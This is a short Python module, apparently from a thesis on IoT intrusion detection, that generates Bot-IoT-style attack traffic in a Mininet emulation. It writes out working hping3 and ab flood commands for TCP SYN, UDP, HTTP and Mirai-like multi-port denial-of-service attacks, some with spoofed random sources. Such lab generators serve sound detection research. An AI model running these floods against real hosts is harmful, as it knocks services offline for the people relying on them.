# scripts/attack_generator.py
# Standalone Bot-IoT-style attack injectors.
# Mirrors the attack helpers inside mininet_topology.py.

import time

class BotIoTStyleAttacks:
    """Attack generators matching thesis Tables 4.6–4.10."""

    @staticmethod
    def tcp_syn_flood(attacker, target_ip, duration=30, pps=1000):
        """TCP SYN flood (Table 4.7 DoS/DDoS variant)."""
        attacker.cmd(
            f"timeout {duration} hping3 -S -p 80 --flood "
            f"--rand-source {target_ip} > /dev/null 2>&1 &")

    @staticmethod
    def udp_flood(attacker, target_ip, duration=30, pps=5000):
        """UDP flood (Table 4.7)."""
        attacker.cmd(
            f"timeout {duration} hping3 --udp -p 53 --flood "
            f"{target_ip} > /dev/null 2>&1 &")

    @staticmethod
    def http_flood(attacker, victim, duration=30, workers=50):
        """HTTP flood (Table 4.7)."""
        victim.cmd("python3 -m http.server 80 > /dev/null 2>&1 &")
        time.sleep(0.5)
        attacker.cmd(
            f"timeout {duration} ab -n 100000 -c {workers} "
            f"http://{victim.IP()}/ > /dev/null 2>&1 &")

    @staticmethod
    def mirai_burst(attacker, target_ip, duration=30):
        """Mirai-like peak (Table 4.9)."""
        for port in (80, 443, 8080):
            attacker.cmd(
                f"timeout {duration} hping3 -S -p {port} --flood "
                f"{target_ip} > /dev/null 2>&1 &")
        attacker.cmd(
            f"timeout {duration} hping3 --udp -p 53 --flood "
            f"{target_ip} > /dev/null 2>&1 &")